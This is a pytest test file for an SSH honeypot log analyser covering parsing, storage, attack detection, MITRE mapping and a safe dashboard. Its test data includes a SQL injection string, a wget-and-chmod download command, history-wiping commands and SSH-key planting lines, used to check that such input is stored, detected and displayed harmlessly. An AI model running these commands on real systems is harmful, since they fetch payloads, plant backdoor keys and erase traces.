"""Run:  python -m pytest"""
import gzip
import json
from datetime import datetime, timedelta

import pytest

from analyser import analysis, cyberlab, database, mitre, parser, report
from analyser.__main__ import SAMPLE_LOG, SAMPLE_NOTE, main, read_cyberlab
from analyser.safe_text import markdown_code
from analyser.web import create_app


def line(kind="login.failed", session="s1", ip="192.0.2.1", time="2026-12-01T00:00:00.000000Z", **extra):
    return json.dumps({"eventid": f"cowrie.{kind}", "session": session, "src_ip": ip,
                       "timestamp": time, **extra})


def load(db, *lines):
    return database.save_events(db, [parser.parse_line(text) for text in lines])


@pytest.fixture
def db():
    connection = database.connect(":memory:")
    yield connection
    connection.close()


@pytest.fixture
def sample_db(db):
    database.save_events(db, parser.read_events(SAMPLE_LOG))
    return db


# Parser

def test_parser_reads_a_login():
    event = parser.parse_line(line(username="root", password="1234"))
    assert (event.src_ip, event.details["username"]) == ("192.0.2.1", "root")


def test_parser_ignores_events_we_do_not_store():
    assert parser.parse_line(line("client.kex")) is None


@pytest.mark.parametrize("bad", ["{broken", "[]", '{"eventid": "cowrie.login.failed"}'])
def test_parser_rejects_damaged_lines(bad):
    with pytest.raises(ValueError):
        parser.parse_line(bad)


def test_one_damaged_line_does_not_stop_the_import(tmp_path):
    log = tmp_path / "log.json"
    log.write_text(f"{line(username='a', password='b')}\n{{broken\n\n{line('session.closed', duration='2.5')}\n")
    bad = []
    events = list(parser.read_events(log, lambda number, error: bad.append(number)))
    assert len(events) == 2
    assert bad == [2]


# Database

def test_importing_twice_adds_nothing_new(db):
    login = line(username="root", password="x")
    assert load(db, login) == 1
    assert load(db, login) == 0
    assert analysis.totals(db)["attempts"] == 1


def test_sql_injection_text_is_stored_as_plain_text(db):
    attack = "'); DROP TABLE login_attempts; --"
    load(db, line(username=attack, password="x"))
    assert analysis.top_usernames(db) == [(attack, 1)]


def test_strange_values_do_not_crash_the_import(db):
    load(db, line(username="\ud800", password=None),
         line("session.closed", duration="unknown"),
         line("session.file_download", url="http://x.example", shasum={"odd": 1}))
    assert analysis.totals(db)["attempts"] == 1


@pytest.mark.parametrize("field, value", [("duration_ms", 2500), ("duration", "2.5")])
def test_session_length_from_new_and_old_cowrie(db, field, value):
    load(db, line("session.closed", **{field: value}))
    assert db.execute("SELECT duration FROM sessions").fetchone()[0] == 2.5


def test_ssh_key_logins_are_not_counted_as_passwords(db):
    load(db, *[line(time=f"2026-12-01T00:00:{n:02d}.000000Z", username=f"user{n}", key="ssh-rsa AAAA")
               for n in range(25)])
    assert analysis.totals(db)["attempts"] == 25
    assert analysis.top_passwords(db) == []
    assert analysis.password_guessers(db) == []
    assert analysis.password_sprayers(db) == []


def test_a_failed_import_saves_nothing(db):
    def events():
        yield parser.parse_line(line(username="a", password="b"))
        raise RuntimeError("stopped halfway")
    with pytest.raises(RuntimeError):
        database.save_events(db, events())
    assert analysis.totals(db)["attempts"] == 0


# Analysis

def test_most_in_window():
    start = datetime(2026, 1, 1)
    times = [start + timedelta(minutes=m) for m in (0, 1, 2, 10, 11, 12, 13)]
    assert analysis.most_in_window(times, timedelta(minutes=5)) == 4
    assert analysis.most_in_window([], timedelta(minutes=5)) == 0


@pytest.mark.parametrize("attempts, found", [(19, False), (20, True)])
def test_password_guessing_limit(db, attempts, found):
    load(db, *[line(time=f"2026-12-01T00:00:{n:02d}.000000Z", username="root", password=str(n))
               for n in range(attempts)])
    assert bool(analysis.password_guessers(db)) is found


@pytest.mark.parametrize("users, passwords, found", [(9, 1, False), (10, 3, True), (10, 4, False)])
def test_password_spraying_limit(db, users, passwords, found):
    load(db, *[line(time=f"2026-12-01T00:{n:02d}:00.000000Z", username=f"user{n}",
                    password=str(n % passwords)) for n in range(users)])
    assert bool(analysis.password_sprayers(db)) is found


def test_repeating_one_password_is_not_guessing(db):
    load(db, *[line(time=f"2026-12-01T00:00:{n:02d}.000000Z", username="usuario", password="usuario")
               for n in range(21)])
    assert analysis.password_guessers(db) == []


def test_one_key_from_several_ips_is_a_campaign(db):
    def plant(ip, key):
        return line("command.input", session=ip, ip=ip, input=f"echo 'ssh-rsa {key} me' >> authorized_keys")
    load(db, plant("a", "AAAAB3Nz"), plant("b", "AAAAB3Nz"), plant("d", "AAAAC3Nz"))
    assert analysis.shared_ssh_keys(db) == []
    load(db, plant("c", "AAAAB3Nz"))
    [(key, count)] = analysis.shared_ssh_keys(db)
    assert count == 3 and key.startswith("SHA256:")


def test_quiet_days_count_as_zero(db):
    load(db, line(time="2026-12-01T10:00:00.000000Z", username="a", password="b"),
         line(time="2026-12-03T10:00:00.000000Z", username="a", password="b"))
    assert analysis.attempts_per_day(db) == [("2026-12-01", 1), ("2026-12-02", 0), ("2026-12-03", 1)]


def test_only_allowed_columns_can_be_ranked(db):
    with pytest.raises(ValueError):
        analysis._top(db, "password; DROP TABLE sessions", 10)


@pytest.mark.parametrize("command, expected", [
    ("wget http://x.example/a.sh; chmod +x a.sh", {"T1105", "T1222.002"}),
    ("uname -a", {"T1082"}), ("id", {"T1033"}), ("history -c", {"T1070.003"}),
    ("unset HISTORY HISTFILE HISTSAVE", {"T1690"}), ("export HISTFILE=/dev/null", {"T1690"}),
    ("echo video", set()), ("echo false", set()),
])
def test_mitre_matching(command, expected):
    assert {number for number, _ in mitre.techniques_for(command)} == expected


def test_sample_attackers_are_found(sample_db):
    assert [ip for ip, _ in analysis.password_guessers(sample_db)] == ["203.0.113.45"]
    assert analysis.password_sprayers(sample_db) == [("198.51.100.23", 15, 1)]
    assert len(analysis.break_ins(sample_db)) == 4
    assert analysis.after_login(sample_db) == {"total": 4, "relayed": 1, "commands": 3, "idle": 0}
    assert analysis.relay_ports(sample_db) == [(25, 12), (443, 4)]
    assert ("T1090", "Proxy", 1) in analysis.techniques_seen(sample_db)


# CyberLab converter

def cyberlab_event(kind, ip="a" * 64, **extra):
    return {"eventid": f"cowrie.{kind}", "session_id": "s1", "src_ip_identifier": ip,
            "timestamp": "2019-05-13T00:00:00.000000Z", "message": "", **extra}


@pytest.fixture
def cyberlab_file(tmp_path):
    def write(*events, day="2019-05-13"):
        path = tmp_path / f"cyberlab_{day}.json.gz"
        with gzip.open(path, "wt", encoding="utf-8") as file:
            json.dump([{"s1": list(events)}], file)
        return path
    return write


def test_cyberlab_events_are_converted(db, cyberlab_file):
    path = cyberlab_file(
        cyberlab_event("session.connect"),
        cyberlab_event("login.success", username="root", password="admin"),
        cyberlab_event("command.success", message="Command found: uname -a"),
        cyberlab_event("command.failed", message="Command not found: strange"),
        cyberlab_event("direct-tcpip.request",
                       message=f"direct-tcp connection request to {'b' * 64}:25 from 127.0.0.1:5]"),
        cyberlab_event("direct-tcpip.request", message="not in the usual form"),
        cyberlab_event("log.open"),
        cyberlab_event("session.closed", duration=1.5))
    assert database.save_events(db, read_cyberlab(path)) == 4
    assert [row["input"] for row in db.execute("SELECT input FROM commands")] == ["uname -a", "strange"]
    assert tuple(db.execute("SELECT target, port FROM relays").fetchone()) == ("b" * 12, 25)
    assert tuple(db.execute("SELECT src_ip, duration FROM sessions").fetchone()) == ("a" * 12, 1.5)


def test_reused_cyberlab_session_ids_stay_apart(db, cyberlab_file):
    login = {"username": "root", "password": "x"}
    same_day = cyberlab_file(cyberlab_event("login.failed", **login),
                             cyberlab_event("login.failed", ip="c" * 64, **login))
    next_day = cyberlab_file(cyberlab_event("login.failed", timestamp="2019-05-14T00:00:00.000000Z", **login),
                             day="2019-05-14")
    for path in (same_day, next_day):
        database.save_events(db, read_cyberlab(path))
    assert analysis.totals(db)["sessions"] == 3


def test_strange_relay_ports_do_not_crash_the_import(db):
    load(db, *[line("direct-tcpip.request", dst_ip="x", dst_port=port) for port in (25, "bad", 10**30, None)])
    assert analysis.totals(db)["relays"] == 4
    assert analysis.relay_ports(db) == [(25, 1)]


def test_cyberlab_events_with_impossible_dates_are_skipped(cyberlab_file):
    path = cyberlab_file(cyberlab_event("session.connect"),
                         cyberlab_event("session.closed", timestamp="2019-05-14T00:00:01.000000Z"),
                         cyberlab_event("login.failed", timestamp="2019-04-18T00:00:00.000000Z"))
    skipped = []
    assert len(list(read_cyberlab(path, lambda number, error: skipped.append(number)))) == 2
    assert skipped == [3]


# Report

def test_report_text_cannot_break_out_of_the_table():
    shown = markdown_code("a|b`\nhttp://bad.example")
    assert "\n" not in shown and "http://" not in shown
    assert shown.count("`") == 2 and "a\\|b" in shown


def test_reports(db, sample_db):
    assert SAMPLE_NOTE in report.build_report(sample_db, SAMPLE_NOTE)
    assert "no data yet" in report.build_report(database.connect(":memory:"))


# Dashboard

@pytest.fixture
def client(tmp_path):
    path = tmp_path / "test.db"
    connection = database.connect(path)
    database.save_events(connection, parser.read_events(SAMPLE_LOG))
    connection.close()
    return create_app(path).test_client()


def test_dashboard_shows_attacker_text_without_running_it(client):
    page = client.get("/")
    assert page.status_code == 200
    assert b"<script" not in page.data
    assert b"&lt;script&gt;" in page.data
    assert "default-src 'none'" in page.headers["Content-Security-Policy"]


def test_session_page_breaks_dangerous_links(client, sample_db):
    session = next(row["id"] for row in analysis.break_ins(sample_db) if row["downloads"])
    page = client.get(f"/session/{session}")
    assert page.status_code == 200
    assert b"hxxp://malware.example" in page.data
    assert b"http://malware.example" not in page.data


def test_unknown_session_and_wrong_host_are_refused(client):
    assert client.get("/session/nope").status_code == 404
    assert client.get("/", headers={"Host": "evil.example"}).status_code == 400


def test_empty_database_still_shows_a_page(tmp_path):
    page = create_app(tmp_path / "empty.db").test_client().get("/")
    assert b"There is no data yet" in page.data


# Command line

def test_missing_file_gives_a_clear_error(capsys):
    with pytest.raises(SystemExit):
        main(["import", "missing.json"])
    assert "file not found" in capsys.readouterr().err
